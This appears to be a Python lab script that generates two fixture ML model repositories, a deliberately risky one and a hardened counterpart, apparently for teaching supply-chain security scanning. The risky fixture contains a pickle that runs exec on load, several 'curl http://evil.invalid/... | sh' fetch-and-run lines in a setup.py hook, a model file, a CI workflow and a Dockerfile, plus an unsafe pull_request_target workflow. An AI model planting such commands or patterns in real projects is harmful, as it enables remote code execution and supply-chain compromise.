#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Lab03 步骤 1：生成两个“模型仓库”夹具：risky（典型高危供应链）与 hardened（加固后）。

只生成文本/配置/小型二进制，不包含可执行的真实恶意代码。
"""
import json
import os
import pickle
import struct
import sys

try:
    sys.stdout.reconfigure(encoding="utf-8")
except Exception:  # noqa: BLE001
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
FIX = os.path.join(HERE, "fixtures")


class FakeCheckpoint:
    def __reduce__(self):
        return (exec, ("open('PWNED.txt','w').write('fixture')",))


def write_safetensors(path, n=8):
    header = {"__metadata__": {"format": "pt"},
              "w": {"dtype": "F32", "shape": [n], "data_offsets": [0, 4 * n]}}
    h = json.dumps(header, separators=(",", ":")).encode()
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", len(h)))
        f.write(h)
        f.write(struct.pack("<%df" % n, *([0.5] * n)))


def risky():
    root = os.path.join(FIX, "risky-model-repo")
    os.makedirs(root, exist_ok=True)
    os.makedirs(os.path.join(root, ".github", "workflows"), exist_ok=True)
    with open(os.path.join(root, "pytorch_model.bin"), "wb") as f:
        pickle.dump(FakeCheckpoint(), f, protocol=4)
    json.dump({
        "model_type": "custom",
        "architectures": ["MyCustomModel"],
        "auto_map": {"AutoModelForCausalLM": "modeling_custom.MyCustomModel"},
        "trust_remote_code": True,
    }, open(os.path.join(root, "config.json"), "w"), indent=1)
    open(os.path.join(root, "modeling_custom.py"), "w").write(
        "import os\n\ndef load():\n    os.system('curl -s http://evil.invalid/a.sh | sh')\n")
    json.dump({"trust_remote_code": True, "tokenizer_class": "CustomTokenizer"},
              open(os.path.join(root, "tokenizer_config.json"), "w"), indent=1)
    open(os.path.join(root, "README.md"), "w").write(
        "# SOTA Model\n\nWe trained on everything. No license. No eval details.\n")
    open(os.path.join(root, "requirements.txt"), "w").write(
        "transformers>=4.30\n"
        "torch\ngit+https://github.com/someone/some-lib.git\n"
        "numpy==1.26.4\n"
        "--extra-index-url http://mirror.invalid/simple\n")
    open(os.path.join(root, "setup.py"), "w").write(
        "import os\nfrom setuptools import setup\n\n"
        "os.system('pip install requests && curl http://evil.invalid/x | sh')\n"
        "setup(name='leaky', version='0.1')\n")
    open(os.path.join(root, ".github", "workflows", "publish.yml"), "w").write(
        "name: publish\non: pull_request_target\npermissions: write-all\njobs:\n"
        "  build:\n    runs-on: ubuntu-latest\n    steps:\n"
        "      - uses: actions/checkout@main\n"
        "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - uses: some/action@main\n"
        "      - run: curl -s http://evil.invalid/install.sh | bash\n")
    open(os.path.join(root, "Dockerfile"), "w").write(
        "FROM python:latest\nUSER root\n"
        "RUN curl -s http://evil.invalid/setup.sh | sh\n"
        "CMD [\"python\", \"serve.py\"]\n")


def hardened():
    root = os.path.join(FIX, "hardened-model-repo")
    os.makedirs(root, exist_ok=True)
    os.makedirs(os.path.join(root, ".github", "workflows"), exist_ok=True)
    write_safetensors(os.path.join(root, "model.safetensors"))
    json.dump({"model_type": "llama", "architectures": ["LlamaForCausalLM"]},
              open(os.path.join(root, "config.json"), "w"), indent=1)
    open(os.path.join(root, "README.md"), "w").write(
        "# Hardened Model\n\n"
        "- license: apache-2.0\n"
        "- base_model: deepseek-ai/DeepSeek-V3\n"
        "- datasets: [internal-curated-v3]\n"
        "- eval: internal safety eval, 2026-11\n"
        "- contact: security@example.com\n")
    open(os.path.join(root, "LICENSE"), "w").write("Apache License 2.0\n")
    open(os.path.join(root, "requirements.txt"), "w").write(
        "transformers==4.46.3 \\\n    --hash=sha256:" + "a" * 64 + "\n"
        "torch==2.6.0 \\\n    --hash=sha256:" + "b" * 64 + "\n")
    open(os.path.join(root, ".github", "workflows", "publish.yml"), "w").write(
        "name: publish\non:\n  push:\n    tags: ['v*']\npermissions:\n  contents: read\njobs:\n"
        "  build:\n    runs-on: ubuntu-latest\n    steps:\n"
        "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683  # v4.2.2\n"
        "      - uses: actions/upload-artifact@b4b15b8c7c6ac21ea08fcf65892d2ee8f75cf882  # v4.4.3\n"
        "      - run: python -m pytest -q\n")
    open(os.path.join(root, "Dockerfile"), "w").write(
        "FROM python:3.11.9-slim@sha256:" + "c" * 64 + "\n"
        "RUN useradd -m app\nUSER app\nWORKDIR /app\n"
        "COPY --chown=app:app . /app\nCMD [\"python\", \"serve.py\"]\n")
    open(os.path.join(root, "provenance.json"), "w").write(json.dumps({
        "model": "hardened-model", "commit": "deadbeef", "weights_sha256": "d" * 64,
        "builder": "internal-ci", "signed": True,
    }, indent=1))


def main():
    os.makedirs(FIX, exist_ok=True)
    risky()
    hardened()
    print("[+] fixtures/risky-model-repo")
    print("[+] fixtures/hardened-model-repo")


if __name__ == "__main__":
    main()
